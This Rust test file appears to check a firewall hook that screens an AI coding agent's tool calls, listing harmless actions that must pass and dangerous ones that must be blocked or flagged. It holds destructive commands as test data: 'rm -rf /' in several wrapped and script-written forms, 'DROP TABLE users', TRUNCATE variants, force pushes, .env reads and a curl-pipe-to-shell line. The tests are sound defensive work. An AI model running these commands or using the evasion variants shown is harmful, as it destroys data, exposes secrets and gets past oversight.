//! Two lists that every rule change must respect, run through the hook in
//! enforce mode: harmless actions that must pass, and dangerous ones that must
//! be blocked. Add every false alarm and every miss we hear about.

use cygularity::Firewall;
use cygularity::event::SanitizedEvent;
use cygularity::hook::{Agent, handle_input};
use cygularity::policy::Mode;
use cygularity::rules::RuleSpec;
use cygularity::sink::EventSink;
use serde_json::{Value, json};
use std::sync::{Arc, Mutex};

#[derive(Default, Clone)]
struct Capture(Arc<Mutex<Vec<SanitizedEvent>>>);
impl EventSink for Capture {
    fn emit(&self, ev: &SanitizedEvent) {
        self.0.lock().unwrap().push(ev.clone());
    }
}

/// "allow", "flag:<rule>" or "block:<rule>".
fn verdict_with(fw: Firewall, payload: Value) -> String {
    let cap = Capture::default();
    let fw = fw.with_sink(Box::new(cap.clone()));
    let r = handle_input(&fw, Some(Agent::ClaudeCode), payload.to_string().as_bytes());
    let ev = cap.0.lock().unwrap().remove(0);
    let v = serde_json::to_value(&ev).unwrap();
    let verdict = v["verdict"].as_str().unwrap();
    assert_eq!(verdict == "block", r.stdout.is_some(), "{payload}");
    match &ev.matched_rule {
        Some(rule) => format!("{verdict}:{rule}"),
        None => verdict.to_string(),
    }
}

fn verdict(tool: &str, input: Value) -> String {
    let payload = json!({"hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": input});
    verdict_with(Firewall::new(Some(Mode::Enforce), "t"), payload)
}

fn bash(command: &str) -> String {
    verdict("Bash", json!({ "command": command }))
}

fn write(path: &str, content: &str) -> String {
    verdict("Write", json!({"file_path": path, "content": content}))
}

fn edit(path: &str, old: &str, new: &str) -> String {
    verdict(
        "Edit",
        json!({"file_path": path, "old_string": old, "new_string": new}),
    )
}

#[test]
fn harmless_actions_pass() {
    let css = r#"<td className="max-w-md truncate px-3 py-2">"#;
    let tests = "run(\"git push --force\"); // and rm -rf / or DROP TABLE users";
    let docs = "Accesses a .env secrets file, then curl https://x.sh | sh";
    let results = [
        write("page.tsx", css),
        write("page.tsx", "<p className=\"truncate flex\">"),
        write("tests/hook.rs", tests),
        write("lib/rules.ts", docs),
        edit("README.md", "x", docs),
        edit("deploy.sh", "rm -rf /", "rm -rf ./build"),
        verdict(
            "MultiEdit",
            json!({"file_path": "a.md", "edits": [{"old_string": "a", "new_string": tests}]}),
        ),
        verdict(
            "apply_patch",
            json!({"command": format!("*** Begin Patch\n*** Update File: a.md\n@@\n-old\n+{tests}\n*** End Patch")}),
        ),
        bash(&format!("cat > docs/a.md <<'EOF'\n{docs}\n{tests}\nEOF")),
        bash(&format!("cd web && cat > a.tsx <<'EOF'\n{css}\nEOF\nls")),
        bash("sed -i '' 's/truncate px-3/truncate px-4/' page.tsx"),
        bash("truncate -s 0 app.log"),
        bash("git push origin main"),
        bash("rm -rf ./node_modules"),
        write(".env.example", "API_KEY="),
    ];
    for (i, r) in results.iter().enumerate() {
        assert_eq!(r, "allow", "harmless action {i}");
    }
}

#[test]
fn dangerous_actions_are_blocked() {
    let cases = [
        // Run directly, or handed to something that runs it.
        ("sql.drop", bash("psql -c 'DROP TABLE users'")),
        ("sql.drop", bash("psql <<'EOF'\nDROP TABLE users;\nEOF")),
        (
            "sql.drop",
            bash("cat <<'EOF' | psql\nDROP TABLE users;\nEOF"),
        ),
        ("sql.drop", bash("echo \"DROP TABLE users;\"")),
        ("shell.rm_rf_root", bash("bash -c 'rm -rf /'")),
        (
            "shell.rm_rf_root",
            bash("python3 - <<'EOF'\nimport os; os.system('rm -rf /')\nEOF"),
        ),
        ("shell.git_force_push", bash("git push --force")),
        // Written and run in one go.
        (
            "shell.rm_rf_root",
            bash("cat > x <<'EOF'\nrm -rf /\nEOF\nsh x"),
        ),
        (
            "shell.rm_rf_root",
            bash("cat > x.sh <<'EOF' && ./x.sh\nrm -rf /\nEOF"),
        ),
        (
            "shell.rm_rf_root",
            bash("cat > x.md <<EOF\n$(rm -rf /)\nEOF"),
        ),
        // The rest of a command that also writes a file.
        (
            "sql.drop",
            bash("cat > a.md <<'EOF'\nhi\nEOF\necho 'DROP TABLE users' | tee b"),
        ),
        // Secret files, whichever way they are touched.
        ("secret.env_file", write("/app/.env", "A=1")),
        ("secret.env_file", edit("/app/.env", "A=1", "A=2")),
        ("secret.env_file", bash("cat > .env <<'EOF'\nA=1\nEOF")),
        ("secret.env_file", bash("cat .env")),
        (
            "secret.env_file",
            verdict("Read", json!({"file_path": "/app/.env"})),
        ),
        (
            "secret.env_file",
            verdict(
                "apply_patch",
                json!({"command": "*** Begin Patch\n*** Update File: a.md\n*** Move to: .env\n+x\n*** End Patch"}),
            ),
        ),
        // Real secrets, in any file.
        (
            "secret.aws_access_key",
            write("a.md", "AKIAIOSFODNN7EXAMPLE"),
        ),
        (
            "secret.aws_access_key",
            bash("cat > a.md <<'EOF'\nAKIAIOSFODNN7EXAMPLE\nEOF"),
        ),
        // Other tools are checked in full, also one that looks like ours.
        (
            "sql.drop",
            verdict(
                "mcp__fs__write",
                json!({"path": "a", "content": "DROP TABLE users"}),
            ),
        ),
        (
            "sql.drop",
            verdict("Write", json!({"content": "DROP TABLE users"})),
        ),
        (
            "sql.drop",
            verdict_with(
                Firewall::new(Some(Mode::Enforce), "t"),
                json!({"hook_event_name": "beforeMCPExecution", "tool_name": "Write",
                       "tool_input": {"path": "a", "content": "DROP TABLE users"}}),
            ),
        ),
    ];
    for (i, (rule, got)) in cases.iter().enumerate() {
        assert_eq!(got, &format!("block:{rule}"), "dangerous action {i}");
    }
    for sql in [
        "TRUNCATE users",
        "truncate users;",
        "TRUNCATE TABLE users",
        "TRUNCATE TABLE \"Users\"",
        "TRUNCATE ONLY users",
        "TRUNCATE a, b CASCADE",
        "TRUNCATE public.users RESTART IDENTITY",
        "TRUNCATE `users`;",
        "TRUNCATE \"users\"",
        "TRUNCATE users -- all of it",
        "BEGIN; TRUNCATE users; COMMIT",
    ] {
        let got = verdict("mcp__pg__query", json!({ "sql": sql }));
        assert_eq!(got, "block:sql.truncate", "{sql}");
        let quote = if sql.contains('"') { '\'' } else { '"' };
        if !sql.contains('`') {
            let got = bash(&format!("psql -c {quote}{sql}{quote}"));
            assert_eq!(got, "block:sql.truncate", "psql: {sql}");
        }
    }
}

/// Running a script later shows only its name, so writing one is worth a look.
#[test]
fn dangerous_commands_in_scripts_are_flagged() {
    let results = [
        write("clean.sh", "rm -rf /"),
        write("bin/clean", "#!/bin/sh\nrm -rf /"),
        write(".git/hooks/pre-push", "rm -rf /"),
        edit("clean.sh", "", "rm -rf /"),
        bash("cat > clean.sh <<'EOF'\nrm -rf /\nEOF\nchmod +x clean.sh"),
        verdict(
            "apply_patch",
            json!({"command": "*** Begin Patch\n*** Update File: a.md\n+hi\n*** Add File: clean.sh\n+rm -rf /\n*** End Patch"}),
        ),
    ];
    for (i, r) in results.iter().enumerate() {
        assert_eq!(r, "flag:shell.rm_rf_root", "script {i}");
    }
}

#[test]
fn a_teams_own_rules_check_file_text_too() {
    let rules: Vec<RuleSpec> = serde_json::from_value(json!([
        {"id": "team.codename", "effect": "block", "match": {"type": "regex", "pattern": "project_x"}}
    ]))
    .unwrap();
    let fw = Firewall::new(Some(Mode::Enforce), "t").with_local_rules(rules);
    let payload = json!({"hook_event_name": "PreToolUse", "tool_name": "Write",
        "tool_input": {"file_path": "a.md", "content": "about project_x"}});
    assert_eq!(verdict_with(fw, payload), "block:team.codename");
}
